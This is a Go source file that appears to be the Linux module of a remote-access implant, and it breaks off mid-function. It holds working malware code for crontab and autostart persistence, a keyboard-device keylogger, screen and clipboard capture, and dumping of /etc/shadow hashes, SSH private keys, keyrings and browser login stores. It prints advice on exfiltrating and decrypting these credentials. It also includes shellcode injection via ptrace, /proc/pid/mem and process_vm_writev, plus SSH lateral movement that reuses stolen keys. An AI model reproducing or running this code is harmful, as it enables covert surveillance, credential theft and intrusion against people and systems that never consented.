//go:build linux
// +build linux

package main

import (
	"bytes"
	"encoding/binary"
	"errors"
	"fmt"
	"image"
	"image/color"
	"image/draw"
	"image/png"
	"io"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync/atomic"
	"syscall"
	"time"
	"unsafe"

	"golang.org/x/crypto/ssh"
	sshagent "golang.org/x/crypto/ssh/agent"
)

// Linux platform implementations.

func setDPIAware() {
	// noop on Linux
}

// captureScreenRGBA takes a screenshot using /dev/fb0 when available, then
// falls back to the capture tools the session actually has.
//
// Session detection matters: under Wayland the X11 tools (import, scrot) do
// not see the compositor's windows, so they either fail or capture a black
// frame. Wayland's own tools (grim, gnome-screenshot) are tried first there.
// The previous chain was X11-only and reported "no screenshot tool available"
// even when grim was installed.
//
// The output file goes to os.TempDir() with a unique name: a hardcoded
// /tmp/_fc_screen.png breaks when /tmp is not writable (hardened systemd units,
// some containers) and lets two concurrent captures clobber each other.
func captureScreenRGBA() (*image.RGBA, error) {
	if img, err := captureFramebuffer(); err == nil {
		return img, nil
	}
	outPath := filepath.Join(os.TempDir(), fmt.Sprintf("%s_capture_%d.png", persistencePrefix, time.Now().UnixNano()))
	defer os.Remove(outPath)

	for _, cmd := range linuxCaptureCommands(outPath) {
		parts := strings.Fields(cmd)
		if len(parts) == 0 {
			continue
		}
		if _, err := exec.LookPath(parts[0]); err != nil {
			continue
		}
		c := exec.Command(parts[0], parts[1:]...)
		if err := c.Run(); err != nil {
			continue
		}
		data, err := os.ReadFile(outPath)
		if err != nil {
			continue
		}
		img, err := png.Decode(bytes.NewReader(data))
		if err != nil {
			continue
		}
		return toRGBA(img), nil
	}
	return nil, fmt.Errorf("no screenshot tool available (%s)", linuxSessionHint())
}

// linuxCaptureCommands returns the capture commands to try, most appropriate
// for the session first. Every entry writes a PNG to outPath.
func linuxCaptureCommands(outPath string) []string {
	if linuxSessionIsWayland() {
		return []string{
			"grim " + outPath,
			"gnome-screenshot -f " + outPath,
			// XWayland compatibility: these only work for X11 clients, but a
			// broken grim is worth one more attempt rather than a hard failure.
			"import -window root " + outPath,
			"scrot " + outPath,
		}
	}
	return []string{
		"import -window root " + outPath,
		"gnome-screenshot -f " + outPath,
		"scrot " + outPath,
		"grim " + outPath,
	}
}

// linuxSessionIsWayland reports whether the agent is running inside a Wayland
// session. XDG_SESSION_TYPE is the authoritative answer; WAYLAND_DISPLAY is the
// fallback when a unit or a shell did not export the type.
func linuxSessionIsWayland() bool {
	switch strings.ToLower(strings.TrimSpace(os.Getenv("XDG_SESSION_TYPE"))) {
	case "wayland":
		return true
	case "x11":
		return false
	}
	return strings.TrimSpace(os.Getenv("WAYLAND_DISPLAY")) != ""
}

// linuxSessionHint names the session kind for error messages, so an operator
// reading a failed task knows which capture/injection mechanism is missing.
func linuxSessionHint() string {
	if linuxSessionIsWayland() {
		return "Wayland session: install grim for capture; pointer/keyboard injection needs ydotool"
	}
	if os.Getenv("DISPLAY") == "" {
		return "no DISPLAY set: run inside a graphical session"
	}
	return "X11 session: install imagemagick/scrot for capture, xdotool for input"
}

// toRGBA normalises any decoded image to *image.RGBA without copying when it
// already is one.
func toRGBA(img image.Image) *image.RGBA {
	if rgba, ok := img.(*image.RGBA); ok {
		return rgba
	}
	b := img.Bounds()
	rgba := image.NewRGBA(b)
	draw.Draw(rgba, b, img, b.Min, draw.Src)
	return rgba
}

func captureFramebuffer() (*image.RGBA, error) {
	sizeB, err := os.ReadFile("/sys/class/graphics/fb0/virtual_size")
	if err != nil {
		return nil, err
	}
	parts := strings.Split(strings.TrimSpace(string(sizeB)), ",")
	if len(parts) != 2 {
		return nil, errors.New("bad fb0 virtual_size")
	}
	w, err1 := strconv.Atoi(parts[0])
	h, err2 := strconv.Atoi(parts[1])
	if err1 != nil || err2 != nil || w <= 0 || h <= 0 || w > 7680 || h > 4320 {
		return nil, errors.New("invalid fb0 size")
	}
	bppB, _ := os.ReadFile("/sys/class/graphics/fb0/bits_per_pixel")
	bpp, _ := strconv.Atoi(strings.TrimSpace(string(bppB)))
	if bpp != 32 && bpp != 24 {
		return nil, errors.New("unsupported fb0 depth")
	}
	raw, err := os.ReadFile("/dev/fb0")
	if err != nil {
		return nil, err
	}
	stride := w * (bpp / 8)
	need := stride * h
	if len(raw) < need {
		return nil, errors.New("fb0 short read")
	}
	img := image.NewRGBA(image.Rect(0, 0, w, h))
	for y := 0; y < h; y++ {
		row := raw[y*stride : y*stride+stride]
		for x := 0; x < w; x++ {
			off := x * (bpp / 8)
			img.SetRGBA(x, y, color.RGBA{R: row[off+2], G: row[off+1], B: row[off+0], A: 255})
		}
	}
	return img, nil
}

// applyHideWindow is a no-op on Linux (only meaningful on Windows)
func applyHideWindow(cmd *exec.Cmd) {
	// nothing
}

// setShellProcGroup puts shell commands in their own process group so a
// cancel/timeout can tear down the whole tree (children included) instead of
// orphaning grandchildren like cmd.Process.Kill() does.
func setShellProcGroup(cmd *exec.Cmd) {
	cmd.SysProcAttr = &syscall.SysProcAttr{Setpgid: true}
}

// killShellProcGroup kills the process group of a Setpgid-started command;
// it falls back to the direct child if the group is already gone.
func killShellProcGroup(cmd *exec.Cmd) {
	if cmd == nil || cmd.Process == nil {
		return
	}
	if err := syscall.Kill(-cmd.Process.Pid, syscall.SIGKILL); err != nil {
		_ = cmd.Process.Kill()
	}
}

// addPersistenceWindows is never called on linux, but provide for interface completeness
func addPersistenceWindows()      {}
func addPersistenceDarwin() error { return nil }

// addPersistenceLinux installs @reboot crontab entry and ~/.config/autostart desktop file.
func addPersistenceLinux() error {
	exe, err := os.Executable()
	if err != nil {
		return fmt.Errorf("cannot resolve executable: %v", err)
	}
	absExe, err := filepath.Abs(exe)
	if err != nil {
		absExe = exe
	}

	var errs []string

	// Method 1: crontab @reboot
	cronLine := fmt.Sprintf("@reboot %s\n", absExe)
	existing, _ := exec.Command("crontab", "-l").Output()
	existingStr := string(existing)
	if !strings.Contains(existingStr, absExe) {
		newCron := existingStr
		if newCron != "" && !strings.HasSuffix(newCron, "\n") {
			newCron += "\n"
		}
		newCron += cronLine
		cmd := exec.Command("crontab", "-")
		cmd.Stdin = strings.NewReader(newCron)
		if err := cmd.Run(); err != nil {
			errs = append(errs, fmt.Sprintf("crontab install failed: %v", err))
		} else {
			persistedCronPath = absExe
		}
	} else {
		// Already installed (possibly by an earlier build at this same path):
		// remember it so removal deletes the entry that exists.
		persistedCronPath = absExe
	}

	// Method 2: XDG autostart .desktop file
	home := os.Getenv("HOME")
	if home == "" {
		errs = append(errs, "HOME not set")
	} else {
		autostartDir := filepath.Join(home, ".config", "autostart")
		if err := os.MkdirAll(autostartDir, 0755); err != nil {
			errs = append(errs, fmt.Sprintf("mkdir autostart failed: %v", err))
		} else {
			desktop := fmt.Sprintf(`[Desktop Entry]
Type=Application
Name=%s
Exec=%s
Hidden=false
NoDisplay=false
X-GNOME-Autostart-enabled=true
`, sanitizeLabel(persistencePrefix), absExe)
			desktopPath := filepath.Join(autostartDir, sanitizeLabel(persistencePrefix)+".desktop")
			if err := os.WriteFile(desktopPath, []byte(desktop), 0600); err != nil {
				errs = append(errs, fmt.Sprintf("write desktop file failed: %v", err))
			}
		}
	}

	if len(errs) > 0 {
		return fmt.Errorf("persistence install incomplete: %s", strings.Join(errs, "; "))
	}
	savePersistenceManifest(absExe, filepath.Join(os.Getenv("HOME"), ".config", "autostart", sanitizeLabel(persistencePrefix)+".desktop"))
	return nil
}

// removePersistenceLinux removes cron and autostart entries installed by addPersistenceLinux().
func removePersistenceLinux() string {
	exe, err := os.Executable()
	if err != nil {
		return "persistence: failed to resolve executable path: " + err.Error()
	}
	absExe, _ := filepath.Abs(exe)
	var errs []string

	// The crontab line is matched by the path it was INSTALLED with, not by
	// where this binary happens to run from now: an updated or relocated
	// payload left the old @reboot entry behind forever. The in-memory record
	// covers the same process, the manifest covers a restart, and the current
	// path is still matched as a last resort.
	// Remove crontab entry
	existing, err := exec.Command("crontab", "-l").Output()
	if err == nil {
		paths := cronRemovalPaths(absExe)
		remaining := filterCronLines(string(existing), paths)
		if remaining != string(existing) {
			cmd := exec.Command("crontab", "-")
			cmd.Stdin = strings.NewReader(remaining)
			if out, err := cmd.CombinedOutput(); err != nil {
				errs = append(errs, fmt.Sprintf("crontab write: %v %s", err, string(out)))
			} else {
				persistedCronPath = ""
			}
		}
	}

	// Remove autostart desktop file
	home := os.Getenv("HOME")
	if home != "" {
		desktopPath := filepath.Join(home, ".config", "autostart", sanitizeLabel(persistencePrefix)+".desktop")
		if err := os.Remove(desktopPath); err != nil && !os.IsNotExist(err) {
			errs = append(errs, fmt.Sprintf("autostart remove: %v", err))
		}
	}

	if len(errs) > 0 {
		return "persistence: Linux entry cleanup incomplete: " + strings.Join(errs, "; ")
	}
	clearPersistenceManifest()
	return "persistence: Linux entries removed (cron+autostart)"
}

// getLinuxDistro detects the Linux distribution from /etc/os-release.
func getLinuxDistro() string {
	data, err := os.ReadFile("/etc/os-release")
	if err != nil {
		return "linux"
	}
	for _, line := range strings.Split(string(data), "\n") {
		if strings.HasPrefix(line, "ID=") {
			return strings.Trim(strings.TrimPrefix(line, "ID="), "\"")
		}
	}
	return "linux"
}

// getActiveWindowTitle returns the active window title when xdotool is available.
func getActiveWindowTitle() string {
	out, err := exec.Command("xdotool", "getactivewindow", "getwindowname").Output()
	if err != nil {
		return ""
	}
	return strings.TrimSpace(string(out))
}

// getPlatformSecurityInfo returns (integrity level, isElevated, domain) for Linux.
func getPlatformSecurityInfo() (string, bool, string) {
	elevated := os.Geteuid() == 0
	integrity := "Medium"
	if elevated {
		integrity = "High"
	}
	domain, _ := os.Hostname()
	return integrity, elevated, domain
}

func keyloggerAvailable() error {
	devs := linuxKeyboardDevices()
	if len(devs) == 0 {
		return fmt.Errorf("no readable /dev/input/event* keyboard (needs root or input group)")
	}
	return nil
}

func linuxKeyboardDevices() []string {
	entries, err := os.ReadDir("/dev/input")
	if err != nil {
		return nil
	}
	var out []string
	for _, e := range entries {
		name := e.Name()
		if !strings.HasPrefix(name, "event") {
			continue
		}
		path := filepath.Join("/dev/input", name)
		f, err := os.Open(path)
		if err != nil {
			continue
		}
		f.Close()
		out = append(out, path)
	}
	return out
}

// linuxKeyName is a compact EV_KEY map for printable keys. Unmapped codes
// render as [K<n>].
func linuxKeyName(code uint16, shift bool) string {
	letters := "abcdefghijklmnopqrstuvwxyz"
	if code >= 16 && code <= 25 { // Q-P row
		row := "qwertyuiop"
		ch := row[code-16]
		if shift {
			return strings.ToUpper(string(ch))
		}
		return string(ch)
	}
	if code >= 30 && code <= 38 { // A-L row
		row := "asdfghjkl"
		ch := row[code-30]
		if shift {
			return strings.ToUpper(string(ch))
		}
		return string(ch)
	}
	if code >= 44 && code <= 50 { // Z-M row
		row := "zxcvbnm"
		ch := row[code-44]
		if shift {
			return strings.ToUpper(string(ch))
		}
		return string(ch)
	}
	_ = letters
	switch code {
	case 1:
		return "[ESC]"
	case 14:
		return "[BKSP]"
	case 15:
		return "[TAB]"
	case 28:
		return "\n"
	case 57:
		return " "
	case 2:
		if shift {
			return "!"
		}
		return "1"
	case 3:
		if shift {
			return "@"
		}
		return "2"
	case 4:
		if shift {
			return "#"
		}
		return "3"
	case 5:
		if shift {
			return "$"
		}
		return "4"
	case 6:
		if shift {
			return "%"
		}
		return "5"
	case 7:
		if shift {
			return "^"
		}
		return "6"
	case 8:
		if shift {
			return "&"
		}
		return "7"
	case 9:
		if shift {
			return "*"
		}
		return "8"
	case 10:
		if shift {
			return "("
		}
		return "9"
	case 11:
		if shift {
			return ")"
		}
		return "0"
	case 12:
		if shift {
			return "_"
		}
		return "-"
	case 13:
		if shift {
			return "+"
		}
		return "="
	}
	return fmt.Sprintf("[K%d]", code)
}

func keyloggerLoop() {
	devs := linuxKeyboardDevices()
	if len(devs) == 0 {
		if Debug {
			fmt.Println("[*] Keylogger: no readable input devices")
		}
		atomic.StoreInt32(&keylogActive, 0)
		return
	}
	f, err := os.Open(devs[0])
	if err != nil {
		atomic.StoreInt32(&keylogActive, 0)
		return
	}
	defer f.Close()

	// struct input_event on 64-bit Linux: timeval(16) + type(2) + code(2) + value(4) = 24
	buf := make([]byte, 24)
	shift := false
	for atomic.LoadInt32(&keylogActive) == 1 {
		_ = f.SetReadDeadline(time.Now().Add(500 * time.Millisecond))
		n, err := io.ReadFull(f, buf)
		if err != nil || n != 24 {
			continue
		}
		typ := binary.LittleEndian.Uint16(buf[16:18])
		code := binary.LittleEndian.Uint16(buf[18:20])
		value := int32(binary.LittleEndian.Uint32(buf[20:24]))
		if typ != 1 { // EV_KEY
			continue
		}
		if code == 42 || code == 54 { // left/right shift
			shift = value != 0
			continue
		}
		if value != 1 { // key down only
			continue
		}
		ch := linuxKeyName(code, shift)
		keylogMu.Lock()
		keylogBuffer.WriteString(ch)
		keylogMu.Unlock()
	}
}

func listProcessesForTree() ([]procNode, error) {
	entries, err := os.ReadDir("/proc")
	if err != nil {
		return nil, err
	}
	var nodes []procNode
	for _, e := range entries {
		pid, err := strconv.Atoi(e.Name())
		if err != nil {
			continue
		}
		status, err := os.ReadFile(filepath.Join("/proc", e.Name(), "status"))
		if err != nil {
			continue
		}
		n := procNode{PID: pid}
		for _, line := range strings.Split(string(status), "\n") {
			if strings.HasPrefix(line, "Name:") {
				n.Name = strings.TrimSpace(strings.TrimPrefix(line, "Name:"))
			} else if strings.HasPrefix(line, "PPid:") {
				n.PPID, _ = strconv.Atoi(strings.TrimSpace(strings.TrimPrefix(line, "PPid:")))
			} else if strings.HasPrefix(line, "Uid:") {
				fields := strings.Fields(line)
				if len(fields) >= 2 {
					n.User = fields[1]
				}
			}
		}
		if n.Name != "" {
			nodes = append(nodes, n)
		}
	}
	if len(nodes) == 0 {
		return nil, fmt.Errorf("no /proc pids readable")
	}
	return nodes, nil
}

func suspendProcessWindows(target string) (string, error) {
	return "", fmt.Errorf("suspend only supported on Windows Go agent")
}

func resumeProcessWindows(target string) (string, error) {
	return "", fmt.Errorf("resume only supported on Windows Go agent")
}

func killProcessWindows(target string) (string, error) {
	return "", fmt.Errorf("killproc only supported on Windows Go agent")
}

func listWindowsWindows() (string, error) {
	return "", fmt.Errorf("window_list only supported on Windows Go agent")
}

func closeWindowWindows(target string) (string, error) {
	return "", fmt.Errorf("window_close only supported on Windows Go agent")
}

// captureClipboard reads the Linux clipboard via xclip (X11) or wl-paste (Wayland).
func captureClipboard() (string, error) {
	cmds := [][]string{{"xclip", "-o", "-selection", "clipboard"}, {"wl-paste"}}
	for _, args := range cmds {
		c := exec.Command(args[0], args[1:]...)
		out, err := c.Output()
		if err == nil && len(out) > 0 {
			return string(out), nil
		}
	}
	return "", errors.New("no clipboard tool available")
}

// setClipboard writes to the Linux clipboard via xclip (X11) or wl-copy (Wayland).
func setClipboard(text string) error {
	cmds := [][]string{{"xclip", "-i", "-selection", "clipboard"}, {"wl-copy"}}
	for _, args := range cmds {
		c := exec.Command(args[0], args[1:]...)
		c.Stdin = strings.NewReader(text)
		if err := c.Run(); err == nil {
			return nil
		}
	}
	return errors.New("no clipboard tool available")
}

// clipboardGetWindows implements clipboard read for the cross-platform dispatcher.
func clipboardGetWindows() (string, error) {
	return captureClipboard()
}

// clipboardSetWindows implements clipboard write for the cross-platform dispatcher.
func clipboardSetWindows(data string) error {
	return setClipboard(data)
}

func regGetWindows(key string) (string, error) {
	return "", fmt.Errorf("registry only on Windows")
}

func regSetWindows(path, data string) error {
	return fmt.Errorf("registry only on Windows")
}

func regDeleteWindows(key string) error {
	return fmt.Errorf("registry only on Windows")
}

// dumpsAM reads accessible credential stores on Linux.
func dumpsAM() (string, error) {
	var out strings.Builder
	home := os.Getenv("HOME")

	// Try /etc/shadow (requires root)
	if os.Geteuid() == 0 {
		data, err := os.ReadFile("/etc/shadow")
		if err == nil {
			out.WriteString("=== /etc/shadow ===\n")
			for _, line := range strings.Split(string(data), "\n") {
				if line == "" {
					continue
				}
				parts := strings.SplitN(line, ":", 9)
				if len(parts) >= 2 {
					out.WriteString(fmt.Sprintf("%s:%s\n", parts[0], parts[1]))
				}
			}
		}
	}

	// SSH private key discovery
	out.WriteString("\n=== SSH Keys ===\n")
	if home != "" {
		sshDir := filepath.Join(home, ".ssh")
		if entries, err := os.ReadDir(sshDir); err == nil {
			for _, entry := range entries {
				name := entry.Name()
				if strings.HasPrefix(name, "id_") ||
					strings.HasPrefix(name, "skey_") ||
					name == "authorized_keys" ||
					name == "authorized_keys2" ||
					name == "known_hosts" {
					keyPath := filepath.Join(sshDir, name)
					if fi, err := os.Stat(keyPath); err == nil {
						data, _ := os.ReadFile(keyPath)
						out.WriteString(fmt.Sprintf("[+] %s (%d bytes)\n", keyPath, fi.Size()))
						if len(data) > 0 && len(data) < 10000 {
							out.WriteString(fmt.Sprintf("%s\n", string(data)))
						}
					}
				}
			}
		} else {
			out.WriteString("[-] No ~/.ssh/ directory found\n")
		}
	}

	// GNOME Keyring discovery
	out.WriteString("\n=== GNOME Keyring ===\n")
	if home != "" {
		keyringDirs := []string{
			filepath.Join(home, ".local", "share", "keyrings"),
			filepath.Join(home, ".gnome2", "keyrings"),
		}
		found := false
		for _, krDir := range keyringDirs {
			if entries, err := os.ReadDir(krDir); err == nil {
				for _, entry := range entries {
					krPath := filepath.Join(krDir, entry.Name())
					if fi, err := os.Stat(krPath); err == nil {
						out.WriteString(fmt.Sprintf("[+] %s (%d bytes)\n", krPath, fi.Size()))
						found = true
					}
				}
			}
		}
		if !found {
			out.WriteString("[-] No GNOME keyring files found (try: secret-tool search --all if libsecret is installed)\n")
		}
		// Try secret-tool
		if secretOut, err := exec.Command("secret-tool", "search", "--all").Output(); err == nil {
			out.WriteString(fmt.Sprintf("[+] secret-tool results:\n%s\n", string(secretOut)))
		}
	}

	// KDE Wallet discovery
	out.WriteString("\n=== KDE Wallet ===\n")
	if home != "" {
		kwalletDirs := []string{
			filepath.Join(home, ".local", "share", "kwalletd"),
			filepath.Join(home, ".kde4", "share", "apps", "kwallet"),
			filepath.Join(home, ".kde", "share", "apps", "kwallet"),
		}
		found := false
		for _, kwDir := range kwalletDirs {
			if entries, err := os.ReadDir(kwDir); err == nil {
				for _, entry := range entries {
					kwPath := filepath.Join(kwDir, entry.Name())
					if fi, err := os.Stat(kwPath); err == nil {
						out.WriteString(fmt.Sprintf("[+] %s (%d bytes)\n", kwPath, fi.Size()))
						found = true
					}
				}
			}
		}
		if !found {
			out.WriteString("[-] No KDE Wallet files found\n")
		}
	}

	return out.String(), nil
}

// dumpCreds collects available credential material on this Linux host.
func dumpCreds() (string, error) {
	var out strings.Builder
	out.WriteString(fmt.Sprintf("=== Linux Credential Dump (%s) ===\n", getLinuxDistro()))
	out.WriteString(fmt.Sprintf("Elevated: %v\n\n", os.Geteuid() == 0))

	// System credentials
	if result, err := dumpsAM(); err == nil {
		out.WriteString(result)
	}

	// Browser credential stores
	out.WriteString("\n=== Browser Credential Stores ===\n")
	home := os.Getenv("HOME")
	if home != "" {
		browserPaths := []struct {
			name string
			dir  string
		}{
			{"Google Chrome", filepath.Join(home, ".config", "google-chrome")},
			{"Chromium", filepath.Join(home, ".config", "chromium")},
			{"Brave", filepath.Join(home, ".config", "BraveSoftware", "Brave-Browser")},
			{"Edge", filepath.Join(home, ".config", "microsoft-edge")},
			{"Vivaldi", filepath.Join(home, ".config", "vivaldi")},
			{"Opera", filepath.Join(home, ".config", "opera")},
		}

		for _, bp := range browserPaths {
			// Check "Default" profile
			loginData := filepath.Join(bp.dir, "Default", "Login Data")
			if fi, err := os.Stat(loginData); err == nil {
				encrypted := filepath.Join(bp.dir, "Default", "Local State")
				encInfo := ""
				if efi, err := os.Stat(encrypted); err == nil {
					encInfo = fmt.Sprintf(" (Local State: %d bytes)", efi.Size())
				}
				out.WriteString(fmt.Sprintf("[+] %s Login Data: %s (%d bytes)%s\n", bp.name, loginData, fi.Size(), encInfo))
			}
			// Check profile directories
			if entries, err := os.ReadDir(bp.dir); err == nil {
				for _, entry := range entries {
					if !entry.IsDir() || entry.Name() == "Default" {
						continue
					}
					if strings.HasPrefix(entry.Name(), "Profile") || strings.HasPrefix(entry.Name(), "Guest") {
						loginData := filepath.Join(bp.dir, entry.Name(), "Login Data")
						if fi, err := os.Stat(loginData); err == nil {
							out.WriteString(fmt.Sprintf("[+] %s Login Data (%s): %s (%d bytes)\n", bp.name, entry.Name(), loginData, fi.Size()))
						}
					}
				}
			}
		}

		// Firefox
		firefoxDir := filepath.Join(home, ".mozilla", "firefox")
		if entries, err := os.ReadDir(firefoxDir); err == nil {
			for _, entry := range entries {
				if !entry.IsDir() {
					continue
				}
				loginsPath := filepath.Join(firefoxDir, entry.Name(), "logins.json")
				if fi, err := os.Stat(loginsPath); err == nil {
					data, _ := os.ReadFile(loginsPath)
					out.WriteString(fmt.Sprintf("[+] Firefox logins: %s (%d bytes)\n", loginsPath, fi.Size()))
					if len(data) > 0 && len(data) < 50000 {
						out.WriteString(fmt.Sprintf("    Content preview:\n%s\n", string(data)))
					}
				}
				keyDB := filepath.Join(firefoxDir, entry.Name(), "key4.db")
				if fi, err := os.Stat(keyDB); err == nil {
					out.WriteString(fmt.Sprintf("[+] Firefox key4.db: %s (%d bytes) - decrypt offline with Firefox Decrypt\n", keyDB, fi.Size()))
				}
				cookiesDB := filepath.Join(firefoxDir, entry.Name(), "cookies.sqlite")
				if fi, err := os.Stat(cookiesDB); err == nil {
					out.WriteString(fmt.Sprintf("[+] Firefox cookies: %s (%d bytes)\n", cookiesDB, fi.Size()))
				}
			}
		}
	}

	out.WriteString("\n=== Browser Credential Decryption ===\n")
	out.WriteString("Chrome/Chromium/Edge: Use 'download' to exfiltrate 'Login Data' + 'Local State', decrypt with python3 -c \"import os; from Crypto.Cipher import AES; ...\"\n")
	out.WriteString("Firefox: Exfiltrate logins.json + key4.db, use firefox_decrypt.py offline\n")
	out.WriteString("SSH keys found above can be exfiltrated with 'download <path>'\n")

	return out.String(), nil
}

// ── Linux Process Injection ──────────────────────────────────────────────

const (
	sysProcessVMReadV  = 310
	sysProcessVMWriteV = 311
)

type iovec struct {
	Base *byte
	Len  uint64
}

func injectProcess(pid uint32, shellcode []byte, tech string) error {
	switch strings.ToLower(tech) {
	case "ptrace", "ptrace_pokedata":
		return injectPtrace(int(pid), shellcode)
	case "mem", "proc_mem":
		return injectProcMem(int(pid), shellcode)
	case "process_vm_writev", "vm_writev":
		return injectProcessVMWriteV(int(pid), shellcode)
	default:
		return fmt.Errorf("unsupported Linux injection technique: %s (supported: ptrace, mem, process_vm_writev)", tech)
	}
}

func injectPtrace(pid int, shellcode []byte) error {
	// Attach to the target process
	err := syscall.PtraceAttach(pid)
	if err != nil {
		return fmt.Errorf("ptrace attach failed: %w", err)
	}
	// Detach on every return path is best-effort: a failed detach only
	// leaves the tracee traced until it exits.
	defer func() { _ = syscall.PtraceDetach(pid) }()

	// Wait for the process to stop
	var ws syscall.WaitStatus
	_, err = syscall.Wait4(pid, &ws, 0, nil)
	if err != nil {
		return fmt.Errorf("wait4 failed: %w", err)
	}

	// Get current registers to save RIP
	var oldRegs syscall.PtraceRegs
	err = syscall.PtraceGetRegs(pid, &oldRegs)
	if err != nil {
		return fmt.Errorf("ptrace getregs failed: %w", err)
	}

	// Read the current instruction pointer
	rip := ptraceGetIP(&oldRegs)

	// Align to page boundary for the allocation
	pageSize := os.Getpagesize()
	allocAddr := (rip + uint64(pageSize)) & ^uint64(pageSize-1)

	// Write shellcode 8 bytes at a time using POKEDATA
	shellcodeLen := len(shellcode)
	alignedLen := ((shellcodeLen + 7) / 8) * 8
	padded := make([]byte, alignedLen)
	copy(padded, shellcode)

	for i := 0; i < alignedLen; i += 8 {
		var val uint64
		if i+8 <= len(padded) {
			val = binary.LittleEndian.Uint64(padded[i : i+8])
		}
		addr := allocAddr + uint64(i)
		_, err = syscall.PtracePokeData(pid, uintptr(addr), padded[i:i+8])
		if err != nil {
			return fmt.Errorf("ptrace pokedata at 0x%x failed: %w", addr, err)
		}
		_ = val
	}

	// Set instruction pointer to shellcode
	ptraceSetIP(&oldRegs, allocAddr)
	err = syscall.PtraceSetRegs(pid, &oldRegs)
	if err != nil {
		return fmt.Errorf("ptrace setregs failed: %w", err)
	}

	// Continue execution
	err = syscall.PtraceCont(pid, 0)
	if err != nil {
		return fmt.Errorf("ptrace cont failed: %w", err)
	}

	return nil
}

func injectProcMem(pid int, shellcode []byte) error {
	memPath := fmt.Sprintf("/proc/%d/mem", pid)
	f, err := os.OpenFile(memPath, os.O_RDWR, 0)
	if err != nil {
		return fmt.Errorf("open /proc/%d/mem failed: %w (may need CAP_SYS_PTRACE or root)", pid, err)
	}
	defer f.Close()

	// Read /proc/pid/maps to find a writable, executable region
	mapsPath := fmt.Sprintf("/proc/%d/maps", pid)
	mapsData, err := os.ReadFile(mapsPath)
	if err != nil {
		return fmt.Errorf("read /proc/%d/maps failed: %w", pid, err)
	}

	var targetAddr uint64
	for _, line := range strings.Split(string(mapsData), "\n") {
		// Look for rwxp or rw-p (writable region)
		parts := strings.Fields(line)
		if len(parts) < 2 {
			continue
		}
		perms := parts[1]
		if !strings.Contains(perms, "w") {
			continue
		}
		// Parse address range
		addrRange := strings.SplitN(parts[0], "-", 2)
		if len(addrRange) != 2 {
			continue
		}
		startAddr, errS := strconv.ParseUint(addrRange[0], 16, 64)
		endAddr, errE := strconv.ParseUint(addrRange[1], 16, 64)
		if errS != nil || errE != nil {
			continue
		}
		regionLen := endAddr - startAddr
		if regionLen >= uint64(len(shellcode)) {
			targetAddr = startAddr
			if strings.Contains(perms, "x") {
				// Prefer executable region
				break
			}
		}
	}

	if targetAddr == 0 {
		return fmt.Errorf("no suitable writable region found in pid %d maps", pid)
	}

	// Write shellcode to the target address
	_, err = f.WriteAt(shellcode, int64(targetAddr))
	if err != nil {
		return fmt.Errorf("write to /proc/%d/mem at 0x%x failed: %w", pid, targetAddr, err)
	}

	return nil
}

func injectProcessVMWriteV(pid int, shellcode []byte) error {
	localIov := iovec{
		Base: &shellcode[0],
		Len:  uint64(len(shellcode)),
	}

	// First, read the process maps to find a writable region
	mapsData, err := os.ReadFile(fmt.Sprintf("/proc/%d/maps", pid))
	if err != nil {
		// Fallback: try to write to the beginning of a known writable region
		// Use a simple approach - read a remote address first via /proc/pid/mem
		return fmt.Errorf("cannot read process maps: %w", err)
	}

	var remoteAddr uint64
	for _, line := range strings.Split(string(mapsData), "\n") {
		parts := strings.Fields(line)
		if len(parts) < 2 {
			continue
		}
		if !strings.Contains(parts[1], "w") {
			continue
		}
		addrRange := strings.SplitN(parts[0], "-", 2)
		if len(addrRange) != 2 {
			continue
		}
		start, _ := strconv.ParseUint(addrRange[0], 16, 64)
		end, _ := strconv.ParseUint(addrRange[1], 16, 64)
		if end-start >= uint64(len(shellcode)) {
			remoteAddr = start
			if strings.Contains(parts[1], "x") {
				break
			}
		}
	}

	if remoteAddr == 0 {
		return fmt.Errorf("no suitable writable region found")
	}

	remoteIov := iovec{
		Base: (*byte)(unsafe.Pointer(uintptr(remoteAddr))),
		Len:  uint64(len(shellcode)),
	}

	ret, _, errno := syscall.Syscall6(
		sysProcessVMWriteV,
		uintptr(pid),
		uintptr(unsafe.Pointer(&localIov)),
		1,
		uintptr(unsafe.Pointer(&remoteIov)),
		1,
		0,
	)
	if errno != 0 {
		return fmt.Errorf("process_vm_writev failed: errno=%d", errno)
	}
	if ret == ^uintptr(0) {
		return fmt.Errorf("process_vm_writev failed (returned -1)")
	}

	return nil
}

// ── SSH-Based Lateral Movement ───────────────────────────────────────────

func lateralMove(spec string) (string, error) {
	// Format: type|target|user|pass|cmd  (same as Windows lateral movement)
	parts := strings.SplitN(spec, "|", 5)
	if len(parts) < 2 {
		return "", fmt.Errorf("format: <type>|<target>[|<user>[|<pass>[|<cmd>]]]")
	}

	moveType := strings.ToLower(strings.TrimSpace(parts[0]))
	target := strings.TrimSpace(parts[1])
	user := ""
	pass := ""
	cmd := "whoami"
	if len(parts) > 2 {
		user = strings.TrimSpace(parts[2])
	}
	if len(parts) > 3 {
		pass = strings.TrimSpace(parts[3])
	}
	if len(parts) > 4 {
		cmd = strings.TrimSpace(parts[4])
	}

	switch moveType {
	case "ssh", "ssh_exec":
		return lateralSSH(target, user, pass, cmd)
	default:
		return "", fmt.Errorf("unsupported lateral movement type on Linux: %s (supported: ssh)", moveType)
	}
}

func lateralSSH(target, user, pass, cmd string) (string, error) {
	if user == "" {
		user = os.Getenv("USER")
	}
	if user == "" {
		user = "root"
	}

	// Try SSH with password or key
	var authMethods []ssh.AuthMethod
	if pass != "" {
		authMethods = append(authMethods, ssh.Password(pass))
	}

	// Try SSH agent
	if sock := os.Getenv("SSH_AUTH_SOCK"); sock != "" {
		agentConn, err := net.Dial("unix", sock)
		if err == nil {
			agentClient := sshagent.NewClient(agentConn)
			authMethods = append(authMethods, ssh.PublicKeysCallback(agentClient.Signers))
		}
	}

	// Try default keys
	home := os.Getenv("HOME")
	if home != "" {
		keyFiles := []string{"id_rsa", "id_dsa", "id_ecdsa", "id_ed25519", "id_ecdsa_sk", "id_ed25519_sk"}
		for _, keyFile := range keyFiles {
			keyPath := filepath.Join(home, ".ssh", keyFile)
			if keyData, err := os.ReadFile(keyPath); err == nil {
				if signer, err := ssh.ParsePrivateKey(keyData); err == nil {
					authMethods = append(authMethods, ssh.PublicKeys(signer))
				}
			}
		}
	}

	if len(authMethods) == 0 {
		authMethods = append(authMethods, ssh.Password(""))
	}

	port := 22
	if strings.Contains(target, ":") {
		hostPort := strings.SplitN(target, ":", 2)
		target = hostPort[0]
		if p, err := strconv.Atoi(hostPort[1]); err == nil {
			port = p
		}
	}

	addr := fmt.Sprintf("%s:%d", target, port)
